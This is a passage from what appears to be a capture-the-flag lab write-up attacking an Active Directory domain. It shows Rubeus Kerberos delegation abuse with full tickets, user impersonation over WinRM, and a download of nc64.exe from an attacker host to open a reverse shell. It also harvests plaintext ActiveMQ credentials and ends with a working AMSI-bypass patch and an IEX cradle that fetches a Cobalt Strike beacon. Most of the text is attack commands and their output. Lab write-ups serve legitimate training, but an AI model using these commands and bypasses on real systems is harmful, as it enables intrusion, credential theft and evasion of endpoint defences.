      /ticket:doIE9jCCBPKgAwIBBaEDAgEWooIEBTCCBAFhggP9MIID+aADAgEFoQsbCU0zQy5MT0NBT
      KIeMBygAwIBAqEVMBMbBmtyYnRndBsJTTNDLkxPQ0FMo4IDwzCCA7+gAwIBEqEDAgECooIDsQSCA6
      3MkP00gTXk3eKQPGJKfoYjY3I3Bg0T6zCZVoQOLPIWI0qR7oMkgRcV1bQ6iyTdAfbbWeuR/IK7osn
      RC4EckM+t7QvA4Qnr0t6EJtFNEexa2NG5F9sOv5tlDVSRmFec2+zvw5CDv+sO9dgnOFCPv9rxW40F
      Dyz41ccdLuHiRIUT5IgBfT8FR+KF87vc+fFwVDlbqETlzmXUH0or334+YUMdjJDahw/UZAgZh9/U/
      hGpqsHdhujNsgJR+MCARBAuC+1PLtzDrRLFR8/Ay4svRr1KAQN7KVopt2FeMUAtWy2QTHWyMFvl7b
      5sR4jk0INj5p97Iy1/c9K8V/H0B56PCcUxib+z2SxYZ0koNgsTRI4VwmLxXG7lNu512/fUrLxpcbP
      fnAuGAqZuUAKcZquReDRNp3FaKNSphWoY3nTO2ays4hUq3Skhhn3TybM1yg7l4yzdeS+fbBOJ76O2
      RpvaMJk3OjTgbMftyKl3nx8yI4Knlxxj0XixHaS3L2lLGfWeCiRaSnJhRq1A10QA/7IMU+V4MkVLf
      3sxz4A1TCESHuO2lWvMud3QACJiQlp+uZc8mzKDSHzq8ZUXfHwUw5GjnsMz+n05o+a5/HiGtTzysX
      21IukfnHrGDQd2EHd8XVSfhI5ntxhAny3P8WKcBDy5J3gDLqjGZAQA5TeZril/HKT64uk/S8rmOr5
      BSQJGZxXpzMyTs38D1Szi2oGADeSF7mZoN3BS8ebkBgxqxJaOxAnFeGlRjao6je79encUOS/iWmfv
      ooGP296u8xB4y6Hki+1MLH7QFN2gVddZ5UTZKsE45qZzixEfOa8qKbejb/dCAgAquNCKpbL/2VGCJ
      whPrDVVRDZFNy6DBZ29wZI3GjhcSU/K2JnN8vIe0EpHOaPgHVIF19tGzyioeTZdedjRCC7P6LCEUc
      rojWbXJt8bxP3BbJN6Bdp9nwTogKf3OONJhapRn0PfZZQYQdZ0tEd3RNAmqCyWEf5tbUd+wyjwjVE
      2cdObubHOJQtcXiMxZF7G9YReg/XzGybX4hkindZyS/9jkff4BiIaMk/e7L66ASIT4EeaIiSwS9tn
      fCiJxBb59Arn7WYIH+srTRSCYbssbSiCghUW15km5fo4KnVNO6UIWDxdk0JZ+z5JnkL6TGo0++bLX
      dOAyPXDWoPmCbLA3jyFebHN98jzzPZgotC7vFpTv8h5jJ5zNeIxcN7PHr+qMRbBISMxxB6mkHFB1g
      8yubytnDET6Wx4LUm3OIzqRaOB3DCB2aADAgEAooHRBIHOfYHLMIHIoIHFMIHCMIG/oCswKaADAgE
      SoSIEID46bIOxprG+RsD6AyYyOB2Izk7AINDtf+FOAXDBbdlioQsbCU0zQy5MT0NBTKIUMBKgAwIB
      AaELMAkbB3N2Y19zcWyjBwMFAGChAAClERgPMjAyMDA0MjIwOTEwNDFaphEYDzIwMjAwNDIyMTkwM
      DAxWqcRGA8yMDIwMDQyOTA5MDAwMVqoCxsJTTNDLkxPQ0FMqR4wHKADAgECoRUwExsGa3JidGd0Gw
      lNM0MuTE9DQUw= /impersonateuser:svc_apache /domain:m3c.local
      /msdsspn:time/M3WEBAW.M3C.LOCAL /dc:M3DC.M3C.LOCAL /ptt




This will output:


  1       ______          _
  2      (_____ \        | |
  3       _____) )_      _| |__     _____ _   _   ___
  4      |   __   /| | | |    _ \| ___ | | | |/___)
  5      | |   \ \| |_| | |_) ) ____| |_| |___ |
  6      |_|      |_|____/|____/|_____)____/(___/
  7      v1.4.2
  8    [*] Action: S4U
  9    [*] Using domain controller: M3DC.M3C.LOCAL (10.9.20.10)
 10    [*] Building S4U2self request for: 'svc_sql@M3C.LOCAL'
 11    [*] Sending S4U2self request
 12    [+] S4U2self success!
 13    [*] Got a TGS for 'svc_apache@M3C.LOCAL' to 'svc_sql@M3C.LOCAL'

## Page 36

14   [*] base64(ticket.kirbi):
15
     doIFLDCCBSigAwIBBaEDAgEWooIEODCCBDRhggQwMIIELKADAgEFoQsbCU0zQy5MT0NBTKIUMBKg
     AwIB
16
     AaELMAkbB3N2Y19zcWyjggQAMIID/KADAgESoQMCAQKiggPuBIID6koQuPX1SJCtrSU3BmBz1oD8
     LJbY
17
     ADXMJ7bX5ds67yVeSpw9L8GcY5xhkyeDdz41iZ5JOKDApeDyny5VJRK/2zXI+EUHk0hKy3ZUAqoB
     /t0x
18
     Nkcx3mTQewbRtfwtiUJputC3f7wMqH+ZTlhWWR0RPbqqKpLY9XI8KitpPpGSQBbLJ8YK7o9ect39
     hHhx
19
     fhPQIp341XeAjtjEqLWfuVv9oJvUaH7en33rOBes+12tVipcnkufIET6RXxKzytUvNR7xkjxeLpd
     2Dmh
20
     +QUXVfoCHvZhSTm9Ei1HCx86c7eYYI9GdsgAB+F2GaUESkZS9410Cd1fJ4zF28FWH6DwHErih46j
     Oa58
21
     GNeO81txMFZqMsFte3USr7pC1Xh8zPsG4mUu2IwXxMdwtUPv4HCvMP1BtJuHY3+HUtunR10tTJH6
     B0Ly
22
     zereeeAKDAvjE9zwserIcH31gPxU0QZR09BpNfJ1i+L2DVrGzWDd2vZwkE1fv5ttmov+4tzuPpZK
     P7g7
23
     1jubTSn9iTqWJ8dhm2CdFy7x0UtIssr9u6phBXJVrTnK2d3iQ7EUhWKaAaGodHV2uQXXTjlWMNId
     uFvb
24
     pkH4QeF7FtGFh0Q0Kv7q38UAsX3thYwMQFfscsu6rbeWNJCdrZgv9Xk6SzRboCWkRfYF6v+8cjUj
     oDaA
25
     2NZ9V6juhTyku4V4T7oZxDsIUYdrMNnHmKX9TQrrQYCsreCyg09PR7Jljeh0/O0gbwX2Ank4Q+gb
     RuzV
26
     6zopNXlQH9by6zaO7lzYNx30+IjVc4KyFFw9Tvee3OH+CyTzyLlqePyPadjB/dKKUXFAfX+P7yVQ
     JDuE
27
     Ld+knlY9d382uZyVqbRcgXZ8Isly+R3RI6vynnBC3yU2far6m+oj8CFKO9PXxymC3wrW3NFWbIcg
     dLHk
28
     xKrZ4mrgNTi21ZM0QQrqaLj8XkfHqZ5ZKoFHQSd3nbqilaterqwciZk10tfD/2akE9KKH1BoAZ66
     UJza
29
     wQaQDY3qC1X1Na91RhGI7vULSdg/mQy11MepFseahe22Jo67aYG1luYWn9KGH0LS8WQfjAR2+C6G
     Z7y/
30
     +Hx++pDwQLyV4mS3B3igSIylS2Ar/+Yi4j5YDIC/ea1NGoGr1awnKi8U6bH/SlyPv4GMBjJ/rGDX
     waZk
31
     An7LIVNw5jvsHwm8oM9HLKgHW2yl9Wtg36avDEo3J+ntDWykdnu1auSzTiNzaOyvHao4nO8rwb2a
     DWOY

## Page 37

32
     iSkzcZfEmc434S/Emj8fTvnrSr4b6fuk1hM6+VKAwv+60q6+HxHHE6iqaYaZOg0bz3QUprzm9bUH
     QE47
33
     /+AUG35Jf9SWRO6UeDsfXz2PHzYJeKOB3zCB3KADAgEAooHUBIHRfYHOMIHLoIHIMIHFMIHCoCsw
     KaAD
34
     AgESoSIEIPCRRQ4F6onOIvmEqV/zB6whCFZALmWTh6Q1y/EBvLNkoQsbCU0zQy5MT0NBTKIhMB+g
     AwIB
35
     CqEYMBYbFHN2Y19hcGFjaGVATTNDLkxPQ0FMowcDBQBgoQAApREYDzIwMjAwNDE3MTE1NDM5WqYR
     GA8y
36
     MDIwMDQxNzIxMDAwMFqnERgPMjAyMDA0MjQxMTAwMDBaqAsbCU0zQy5MT0NBTKkUMBKgAwIBAaEL
     MAkb
37          B3N2Y19zcWw=
38   [*] Impersonating user 'svc_apache' to target SPN 'time/M3WEBAW.M3C.LOCAL'
39   [*] Using domain controller: M3DC.M3C.LOCAL (10.9.20.10)
40   [*] Building S4U2proxy request for service: 'time/M3WEBAW.M3C.LOCAL'
41   [*] Sending S4U2proxy request
42   [+] S4U2proxy success!
43   [*] base64(ticket.kirbi) for SPN 'time/M3WEBAW.M3C.LOCAL':
44
     doIF1DCCBdCgAwIBBaEDAgEWooIE4DCCBNxhggTYMIIE1KADAgEFoQsbCU0zQy5MT0NBTKIkMCKg
     AwIB
45
     AqEbMBkbBHRpbWUbEU0zV0VCQVcuTTNDLkxPQ0FMo4IEmDCCBJSgAwIBEqEDAgEBooIEhgSCBIJQ
     07Ty
46
     S6aFVSp3FMJAuC3KkADGkY6S3r9H5xDuqTLXaK8IAagYVZCxijIzgH+NAbrOEBGxQvhFkVTnG7Db
     xXPm
47
     8eB3In1uwrHV9kqi8A83kLklZHAXoXy98X7gikT7ox6Tc+XC4rvsNZH26VN8iwjQ9SNteLrxAna0
     ZNK3
48
     ASnzKSXbCXlvf17QBeXnU/QQ6wOqvOubFrAIsD6uX0+cFXEUL7fxwcPuaJLqM+1WdAs1Ht8JL1yT
     5OlO
49
     f/fpnxSIotMAQmu27GtLFMRJuB50T4iNsjjm2EmUEDnah7NM7l8Q7tDV29jozg1CF3CoCULcyfws
     /Tnn
50
     BIjMYcJMCyFDUYvs8cvouzFPJYo0LE21FN2tumiyRnU3eO6EeAkaABqDDjS9oTH6I4agtnmrB1t9
     /NoV
51
     MEcJErgJLSRrpWI9nx8Ykara9tUrLnLswvDJdLczbSNDOddR0BmIjWeLab+e2pGNYdWJFlajdk74
     8bSa
52
     KQYYUzU7Kjr5xXu2SWv3vszV8nS2UPrZqOcVHkwIlMLrJlodgZTn0MLc3/5zZbKcD+o0jkhCOp6b
     D01o
53
     A7uJ6xOKKd66qFYqdLU9n01FkRZiFnYWGApLLsRHi95B3Tl43YuT3dYfb9wQJJxtbFTBl+AMkM3z
     TsvF

## Page 38

54
      2gxuv9H2sJi8uUTMvUI+AwWlouZNn5YTVEBcmwpztV21RfYUYYPrzZqBuZ0Y6gW/CodYdGqRx4sx
      O/S6
 55
      Y5jsX440p7FCneMHBQEetBkPlNpO5tRYJw510QStGcczlm2jfezYr6AA6PgqMHOuZ9WwyUcQzWL8
      6CH5
 56
      ltVNo0zNc3RyesmfZ7Oo+6J3sGjYjgnuajBZdE6PkiKDNQv8yeFeqtvWj/jB0E7iqYiSD2FGI+O9
      Kc4J
 57
      A5FHLgqRZqCSNtwe4m8/CzAQaV+b4vR7vclWXugDL4vPMgiRP+0yyUbHGk25OKM6ELk02OQ897ZS
      qDBO
 58
      38wkvSk482B/BDC/Gl03UTB0jx6LOeQCtUW4kPB3ZHoRQ5gBWYNSUOENz/I34GTDhZ8K7DahXAuB
      nnr2
 59
      bpTEvIaXO7DGvYHsMg7eXb1PZpk3UC7w8fpB5fpzFC7LyiE+FULQ2gbfvnZ/c/qvAk7Xe+JCI7xm
      BvAl
 60
      l0IkBWXjD2hZv+9q06JSwgPSDZG+jeEOF4CUwFt96MgL/wYSkoOPYYwuH3PwXdLbzELqGHM7mI/H
      Ya7Q
 61
      nOZsPvzOu8NqSHEY5RVCMNxSxBf7PrzZwPPDeCNV7E5hZmED6y9jdbs7qaOSeh19HqS7QbHwUxQY
      Nl0r
 62
      BT5SJUF+zBa2Nxj+0IzkMCUgS1Fe634DEvc/HEtHoZizwKFnhJJbkBqEVFG85AEoA8KwZ0Uyv32c
      vU5o
 63
      Hq2fPeecrptVys8r/qCbaDv3OSbspSf9HGkfvyaCtvLhT2kupxj/vXprhI8RSYjQDHXDOsSh/D8t
      XH/q
 64
      cmjbkStlXIo5D2bdAkuxQXdgz7Km/z9E97I5cIiEX7LcH0ma9lhd1n+j6zCCafHWBxYv9X1XcmYe
      7Kz0
 65
      QF7ADM8zRLEOG6OB3zCB3KADAgEAooHUBIHRfYHOMIHLoIHIMIHFMIHCoBswGaADAgERoRIEEBSl
      /n9P
 66
      Krba6c6gRIOlFLqhCxsJTTNDLkxPQ0FMoiEwH6ADAgEKoRgwFhsUc3ZjX2FwYWNoZUBNM0MuTE9D
      QUyj
 67
      BwMFAGChAAClERgPMjAyMDA0MTcxMTU0MzlaphEYDzIwMjAwNDE3MjEwMDAwWqcRGA8yMDIwMDQy
      NDEx
 68
      MDAwMFqoCxsJTTNDLkxPQ0FMqSQwIqADAgECoRswGRsEdGltZRsRTTNXRUJBVy5NM0MuTE9DQUw=
 69   [*] Action: Import Ticket
 70   [+] Ticket successfully imported!




And in the klist :

## Page 39

1   PS C:\users\svc_sql> klist
  2   Current LogonId is 0:0x33f73e
  3   Cached Tickets: (1)
  4   #0>     Client: svc_apache @ M3C.LOCAL
  5           Server: time/M3WEBAW.M3C.LOCAL @ M3C.LOCAL
  6           KerbTicket Encryption Type: AES-256-CTS-HMAC-SHA1-96
  7           Ticket Flags 0x60a10000 -> forwardable forwarded renewable
      pre_authent name_canonicalize
  8           Start Time: 4/17/2020 7:54:39 (local)
  9           End Time:     4/17/2020 17:00:00 (local)
 10           Renew Time: 4/24/2020 7:00:00 (local)
 11           Session Key Type: AES-128-CTS-HMAC-SHA1-96
 12           Cache Flags: 0
 13           Kdc Called:




However, I was unable to get access with this.


Attempt 2

A quote from @Thalpius:



  “
  Ok, since we can impersonate any user for that machine, we can request
  what we want. The trick is that the service (for the TGS) is not validated. So
  you can request a TGS for ANY user for ANY service for that machine.




Which was followed up by:



  “
  Since the account has a session to m3webaw I was expecting a PowerShell
  connection using WSMan (cred-ssp)




This is a really good write-up of getting two kinds of shells, WinRM and PSExec : h
ttps://horizon.guidepointsecurity.com/tutorials/delegating-like-a-boss-abusing-kerbe
ros-delegation-in-active-directory/#constrained

Looking in Web Servers reveals that the m3webaw is in this group.

## Page 40

This group has several applied GPOs, one of which is SERVER WINRM
MGMT@M3C.LOCAL :




This GPO is stored here:


 1   \\m3c.local\sysvol\m3c.local\Policies\{11D18024-2D64-4CE7-8479-
     B41B164B7DAB}\machine\preferences\groups\groups.xml




And it contains:

## Page 41

1    <?xml version="1.0" encoding="utf-8"?>
 2    <Groups clsid="{3125E937-EB16-4b4c-9934-544FC6D24D26}"><Group clsid="
      {6D4A79E4-529C-4481-ABD0-F5BD7EA93BA7}" name="Remote Management Users"
      image="2" changed="2020-01-06 23:31:51" uid="{AC910209-4C59-4F9C-B3B6-
      8071D24CDB7D}"><Properties action="U" newName="" description=""
      deleteAllUsers="0" deleteAllGroups="0" removeAccounts="0" groupSid=""
      groupName="Remote Management Users"><Members><Member name="M3C\Server Admins"
      action="ADD" sid="S-1-5-21-340507432-2615605230-720798708-1312"/></Members>
      </Properties></Group>
 3    </Groups>




In this GPO, it shows that M3C\Server Admins are connected to this GPO.

I then ran a PowerView command to to get these users:


 1    get-domaingroup "server admins" | select -expandproperty member




Which resulted in:


  1   CN=Terri Benson,OU=Server Admins,OU=IT,OU=Users,OU=m3c,DC=m3c,DC=local
  2   CN=Amanda Green,OU=Server Admins,OU=IT,OU=Users,OU=m3c,DC=m3c,DC=local
  3   CN=Silvia Harrison,OU=Server Admins,OU=IT,OU=Users,OU=m3c,DC=m3c,DC=local
  4   CN=Justin Doty,OU=Server Admins,OU=IT,OU=Users,OU=m3c,DC=m3c,DC=local
  5   CN=Ronald Shepard,OU=Server Admins,OU=IT,OU=Users,OU=m3c,DC=m3c,DC=local
  6   CN=Elda Martinez,OU=Server Admins,OU=IT,OU=Users,OU=m3c,DC=m3c,DC=local
  7   CN=David Gaines,OU=Server Admins,OU=IT,OU=Users,OU=m3c,DC=m3c,DC=local
  8   CN=Lorraine McDonald,OU=Server Admins,OU=IT,OU=Users,OU=m3c,DC=m3c,DC=local
  9   CN=Charlene Butcher,OU=Server Admins,OU=IT,OU=Users,OU=m3c,DC=m3c,DC=local
 10   CN=Micheal Crosley,OU=Server Admins,OU=IT,OU=Users,OU=m3c,DC=m3c,DC=local




There are a lot of users here. So, instead of running through them one by one, I
just grabbed the login counts:


 1    get-domainuser | select cn,logoncount




This resulted in a lot of data, but notably this one:


 1    Micheal Crosley               6

## Page 42

As Attempt 1 showed, I can impersonate any user. And, now I know WHO to
impersonate.

First, I need a ticket:


 1   .\Rubeus.exe tgtdeleg




This can all be put together, like so:


 1   .\Rubeus.exe s4u
     /ticket:doIE9jCCBPKgAwIBBaEDAgEWooIEBTCCBAFhggP9MIID+aADAgEFoQsbCU0zQy5MT0NBT
     KIeMBygAwIBAqEVMBMbBmtyYnRndBsJTTNDLkxPQ0FMo4IDwzCCA7+gAwIBEqEDAgECooIDsQSCA6
     1k21A8fH80Xsbz8B77fFgJwlnWuCNiWISX0h7zcOr9/9TiF1SQ7BIC6Bx8ri4iW3aWVDSRVx21ROW
     N8iIZM5XoLMIS+pu3+vHw3/7EvNhWkKSDrRNnWqECmPoGfRmZmPkGE0067tVGRCW7bHlKfQI96OF+
     DPq368ucilcKfeHcJKR8GWx6Xz6wVntovEnuYhmO4v54O4F1bEawScgarwGzH+ZmBhW9pqMyPYqo1
     jW4GaOTwjvYZPgdoueQzvluLZr9SzQ1YlpQNQk1ukCPc6KOTQe1fTZuufC3iBsJztthhMGFkz2/WM
     uk0k4WScfzyK4hfYfZFCXeik2lhRJKgJPiuW/X2kCclmSvKAmStucTUimg69SZkQk4TTnA21zUIWM
     VHGs0JedzbRNTC9dd4C5cbaw7N0D3240eYXdC6fJnOInSR5jkl+eS5bvD6NjxFGPdYWH4NwZROHgT
     qOe+CChvfiz5e+pOOJygpkfy7JnyRjRNI2K8MO0uzaMn0lAgY65Q5XxdFzUEfUpEwDtzXKaz0gPlI
     lKYsoJ5upBUwggy87+pHC2rZVXaAj49LGA7VKiIm88eTtHTd0kmwTUP07uPwd4Xw/jndz4RaFjN5l
     pCF2Upl9YEBUHE6Zuwh+FFxCXV0f90sESQxwoKmRqmDMq/06PK7/Nyw76EDPDXc/9DvQZl+WoeymC
     ejC2uB+Kpt3HXAyu4SBgS7sNIHJQ7CgeTN3N652v969ApKQvHwngnvk/twFSYgPvjx6tpUYLxikpc
     EFuSrF+N1wAXYV2mt0pOnmEyvWqUqYt8Yp1GraNZxs9QQuEe31l/WbamUUHQM0aX/q+MOOapSEwsY
     XBJVaKVKFM8bRADjBiuIVU0wb0+A2A6r72HpywgOw8OIOKCs0sHfwL8JJObjMZ/nh8R6KABIK/j4E
     v3LWJ3jzDyy4jHq39ILtH18ZPGFh280MTWOY7A3+MC77l4Lew5HaO4DTcZgxTzw1M8VEscebJ0svB
     GsJBpEDvFWaPbvs1Du6FltCFLrk2r+JjYIv3r0MWaMPB1YknqQwbG9A4+j83VyvF2gjQn4p0c/a1B
     xLg500lZJAdbKrPOfRrQtdOrRYQZOsWTN68v3MXYiB8rXYcG9Ul3WTwReFvrAsbQUxG2uZr/6Tbx7
     v9/8NBbm7eHMaTgr5lGjeYIG77X01lZ67rjVazUdwAcjG1F9cSLm0FETmVKEr55Odri1AT+W9kEdL
     skWrT83jsJM1lAAwJ2aEGquqOB3DCB2aADAgEAooHRBIHOfYHLMIHIoIHFMIHCMIG/oCswKaADAgE
     SoSIEIEQ8TkiPJZkbvT4GZy7N8T2vpRQBYUawlmAuR1k8aK1goQsbCU0zQy5MT0NBTKIUMBKgAwIB
     AaELMAkbB3N2Y19zcWyjBwMFAGChAAClERgPMjAyMDA1MDIxODMzMjNaphEYDzIwMjAwNTAzMDQzM
     DAyWqcRGA8yMDIwMDUwOTE4MzAwMlqoCxsJTTNDLkxPQ0FMqR4wHKADAgECoRUwExsGa3JidGd0Gw
     lNM0MuTE9DQUw=       /impersonateuser:Micheal.Crosley /domain:m3c.local
     /msdsspn:"time/m3webaw" /altservice:http /ptt




The ticket in klist :

## Page 43

1   Current LogonId is 0:0x49db89
  2   Cached Tickets: (1)
  3   #0>         Client: Micheal.Crosley @ M3C.LOCAL
  4               Server: http/m3webaw @ M3C.LOCAL
  5               KerbTicket Encryption Type: AES-256-CTS-HMAC-SHA1-96
  6               Ticket Flags 0x60a10000 -> forwardable forwarded renewable
      pre_authent name_canonicalize
  7               Start Time: 4/18/2020 9:12:07 (local)
  8               End Time:     4/18/2020 19:00:01 (local)
  9               Renew Time: 4/25/2020 9:00:01 (local)
 10               Session Key Type: AES-128-CTS-HMAC-SHA1-96
 11               Cache Flags: 0
 12               Kdc Called:




Command Execution


First off, create the session:


 1    $session = new-pssession -computername m3webaw




This will give:


 1     Id Name                  ComputerName    ComputerType    State
      ConfigurationName          Availability
 2     -- ----                  ------------    ------------    -----      -----------
      ------        ------------
 3      1 Session1              m3webaw         RemoteMachine   Opened
      Microsoft.PowerShell          Available




So the session is active, now for executing commands:


 1    invoke-command $session {whoami}




Which responds with:


 1    m3webaw




Now for a shell, I'll upload nc64.exe to return a shell:

## Page 44

1    invoke-command $session {powershell -NoP -NonI -c Invoke-WebRequest -Uri
      'http://10.10.14.10/nc64.exe' -OutFile 'c:\\Windows\\Temp\\nc64.exe'}
 2    invoke-command $session {cd 'c:\\Windows\\Temp'; .\nc64.exe 10.10.14.10 80}




And a shell:


 1    listening on [any] 80 ...
 2    connect to [10.10.14.9] from (UNKNOWN) [10.10.110.250] 12833
 3    Microsoft Windows [Version 10.0.17763.1098]


 4    (c) 2018 Microsoft Corporation. All rights reserved.
                    C:\Users\Micheal.Crosley\Documents>whoami
 5    m3c\micheal.crosley
 6    C:\Users\Micheal.Crosley\Documents>hostname
 7    m3webaw




 m3webaw


Running WinPeas doesn't reveal a great deal:


 1    [+] Interesting Services -non Microsoft-(T1007)
 2    [?] Check if you can overwrite some service binary or perform a DLL
      hijacking, also check for unquoted paths
      https://book.hacktricks.xyz/windows/windows-local-privilege-
      escalation#services
 3    [X] Exception: Access denied
 4    ActiveMQ(ActiveMQ)[C:\ActiveMQ\bin\win64\wrapper.exe -s
      C:\ActiveMQ\bin\win64\wrapper.conf
      set.ACTIVEMQ_HOME=C:\ActiveMQ\bin\win64\..\..
      set.ACTIVEMQ_BASE=C:\ActiveMQ\bin\win64\..\..] - Autoload - No quotes and
      Space detected
 5    Possible DLL Hijacking in binary folder: C:\ActiveMQ\bin\win64 (Users
      [AppendData/CreateDirectories WriteData/CreateFiles])
 6    ActiveMQ Broker




Active MQ

On the root of C:\ , there was a ActiveMQ directory:


  1    Volume in drive C is Windows 2016
  2    Volume Serial Number is BCBE-1AF0
  3

## Page 45

4    Directory of C:\
  5
  6   01/24/2020     01:12 AM     <DIR>         ActiveMQ
  7   09/15/2018     03:12 AM     <DIR>         PerfLogs
  8   01/24/2020     01:12 AM     <DIR>         Program Files
  9   09/15/2018     03:21 AM     <DIR>         Program Files (x86)
 10   01/24/2020     04:04 AM                 0 Recovery.txt
 11   04/18/2020     12:43 PM     <DIR>         Temp
 12   02/12/2020     03:17 AM     <DIR>         Users
 13   01/24/2020     05:22 AM     <DIR>         Windows
 14                    1 File(s)               0 bytes
 15                    7 Dir(s)    72,615,645,184 bytes free




Inside the activemq.xml file was this snippet:


 1    <transportConnectors>
 2       <!-- DOS protection, limit concurrent connections to 1000 and frame size
      to 100MB -->
 3       <transportConnector name="openwire" uri="tcp://0.0.0.0:61616?
      maximumConnections=1000&amp;wireFormat.maxFrameSize=104857600"/>
 4       <transportConnector name="amqp" uri="amqp://0.0.0.0:5672?
      maximumConnections=1000&amp;wireFormat.maxFrameSize=104857600"/>
 5       <transportConnector name="stomp" uri="stomp://0.0.0.0:61613?
      maximumConnections=1000&amp;wireFormat.maxFrameSize=104857600"/>
 6       <transportConnector name="mqtt" uri="mqtt://0.0.0.0:1883?
      maximumConnections=1000&amp;wireFormat.maxFrameSize=104857600"/>
 7       <transportConnector name="ws" uri="ws://0.0.0.0:61614?
      maximumConnections=1000&amp;wireFormat.maxFrameSize=104857600"/>
 8    </transportConnectors>




Checking against netstat -an , showed the following listening ports:


  1     TCP    0.0.0.0:135                0.0.0.0:0             LISTENING
  2     TCP    0.0.0.0:445                0.0.0.0:0             LISTENING
  3     TCP    0.0.0.0:1883               0.0.0.0:0             LISTENING
  4     TCP    0.0.0.0:3389               0.0.0.0:0             LISTENING
  5     TCP    0.0.0.0:5672               0.0.0.0:0             LISTENING
  6     TCP    0.0.0.0:5985               0.0.0.0:0             LISTENING
  7     TCP    0.0.0.0:8161               0.0.0.0:0             LISTENING
  8     TCP    0.0.0.0:47001              0.0.0.0:0             LISTENING
  9     TCP    0.0.0.0:49664              0.0.0.0:0             LISTENING
 10     TCP    0.0.0.0:49665              0.0.0.0:0             LISTENING
 11     TCP    0.0.0.0:49666              0.0.0.0:0             LISTENING
 12     TCP    0.0.0.0:49681              0.0.0.0:0             LISTENING
 13     TCP    0.0.0.0:49682              0.0.0.0:0             LISTENING
 14     TCP    0.0.0.0:49683              0.0.0.0:0             LISTENING

## Page 46

15     TCP    0.0.0.0:49692             0.0.0.0:0                LISTENING
 16     TCP    0.0.0.0:49693             0.0.0.0:0                LISTENING
 17     TCP    0.0.0.0:61613             0.0.0.0:0                LISTENING
 18     TCP    0.0.0.0:61614             0.0.0.0:0                LISTENING
 19     TCP    0.0.0.0:61616             0.0.0.0:0                LISTENING
 20     TCP    0.0.0.0:63821             0.0.0.0:0                LISTENING
 21     TCP    127.0.0.1:32000           0.0.0.0:0                LISTENING
 22     TCP    127.0.0.1:32001           0.0.0.0:0                LISTENING




Digging further through the directory ,some credentials were found in
 credentials.properties :




 1    activemq.username=system
 2    activemq.password=manager
 3    guest.password=password




The URL for the app was found in the data directory:



 1    2020-04-18 13:00:26,696 | INFO     | ActiveMQ WebConsole available at
      http://0.0.0.0:8161/ | org.apache.activemq.web.WebConsoleStarter |
      WrapperSimpleAppMain




Various jsp files were then found in C:\ActiveMQ\webapps\admin :


  1    Directory of C:\ActiveMQ\webapps\admin
  2
  3   04/18/2020   08:31 AM      <DIR>          .
  4   04/18/2020   08:31 AM      <DIR>          ..
  5   02/13/2015   11:54 AM               5,643 403.html
  6   02/13/2015   11:54 AM               5,623 404.html
  7   02/13/2015   11:54 AM               5,762 500.html
  8   02/13/2015   11:54 AM               4,124 browse.jsp
  9   02/13/2015   11:54 AM               3,918 connection.jsp
 10   02/13/2015   11:54 AM               2,677 connections.jsp
 11   01/24/2020   01:12 AM      <DIR>          decorators
 12   04/18/2020   08:31 AM                 414 g0dmode.jsp
 13   02/13/2015   11:54 AM               2,311 graph.jsp
 14   01/24/2020   01:12 AM      <DIR>          images
 15   02/13/2015   11:54 AM               2,451 index.jsp
 16   01/24/2020   01:12 AM      <DIR>          js
 17   02/13/2015   11:54 AM               4,373 login.html
 18   02/13/2015   11:54 AM              10,453 message.jsp
 19   01/24/2020   01:12 AM      <DIR>          META-INF

## Page 47

20   02/13/2015     11:54 AM             1,687 network.jsp
 21   02/13/2015     11:54 AM             2,663 queueConsumers.jsp
 22   02/13/2015     11:54 AM             2,712 queueGraph.jsp
 23   02/13/2015     11:54 AM             2,173 queueProducers.jsp
 24   02/13/2015     11:54 AM             3,712 queues.jsp
 25   02/13/2015     11:54 AM             2,141 scheduled.jsp
 26   02/13/2015     11:54 AM             4,280 send.jsp
 27   02/12/2020     07:42 PM             1,497 shell.jsp
 28   02/13/2015     11:54 AM             5,377 slave.jsp
 29   01/24/2020     01:12 AM     <DIR>        styles
 30   02/13/2015     11:54 AM             6,333 subscribers.jsp
 31   01/24/2020     01:12 AM     <DIR>        test
 32   02/13/2015     11:54 AM             2,173 topicProducers.jsp
 33   02/13/2015     11:54 AM             2,988 topics.jsp
 34   02/13/2015     11:54 AM             2,464 topicSubscribers.jsp
 35   01/24/2020     01:12 AM     <DIR>        WEB-INF
 36   01/24/2020     01:12 AM     <DIR>        xml




Running curl against http://10.9.20.12:8161/ and type against index.html ,
shows theyre the same:


 1    <div class="design_attribution">
 2       <a href="http://hiramchirino.com/">Graphic Design By Hiram</a>
 3    </div>
 4    </body>
 5    </html>




Finally, I found C:\activemq\conf\jetty-realm.properties :


 1    admin: 3f18DV^t!svBV4ntcrLRTWi2XaMCDK, admin
 2    #Cyb3rN3t1C5{CR3d$_!n_fil3s}




I know that the service is listening and has an admin directory, so its probably
worth exfiltrating the service.

Based on the flag being here, I think I need to get a shell with these creds. I tried
identifying the user who owned the process like this.

Get the PID:


 1    netstat -ano

## Page 48

Which spits the PID out at 4268 :



 1    TCP     0.0.0.0:8161             0.0.0.0:0            LISTENING        4268




And then this to get the owners:


 1    Get-Process -pid 4268 | select processname,Id,@{l="Owner";e=
      {$owners[$_.id.tostring()]}}




The reveals, nothing:


 1    ProcessName       Id Owner
 2    -----------       -- -----
 3    java            4268




Shell

At this point, I had to use Cobalt Strike . It was configured to operate from 443
and the netcat shell for this host is on 80 . I started by hosting the following:


  1     $Win32 = @"
  2     using System;
  3     using System.Runtime.InteropServices;
  4
  5     public class Win32 {
  6
  7          [DllImport("kernel32")]
  8          public static extern IntPtr GetProcAddress(IntPtr hModule, string
        procName);
  9
 10          [DllImport("kernel32")]
 11          public static extern IntPtr LoadLibrary(string name);
 12
 13          [DllImport("kernel32")]
 14          public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr
        dwSize, uint flNewProtect, out uint lpflOldProtect);
 15
 16     }
 17     "@
 18
 19     Add-Type $Win32

## Page 49

20
 21   $LoadLibrary = [Win32]::LoadLibrary("am" + "si.dll")
 22   $Address = [Win32]::GetProcAddress($LoadLibrary, "Amsi" + "Scan" + "Buffer")
 23   $p = 0
 24   [Win32]::VirtualProtect($Address, [uint32]5, 0x40, [ref]$p)
 25   [Byte[]] $payload = 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3
 26   [System.Runtime.InteropServices.Marshal]::Copy($payload, 0, $Address, 6)
 27
 28   IEX((New-Object
      System.Net.WebClient).DownloadString('http://10.10.14.9:443/a'))




The above bypasses AMSI and then calls another IEX to get a beacon. This can
be encoded like so:


 1    [convert]::ToBase64String([System.Text.encoding]::Unicode.GetBytes("IEX
      ((new-object
      net.webclient).downloadstring('http://10.10.14.9:443/amsi.ps1'))"))




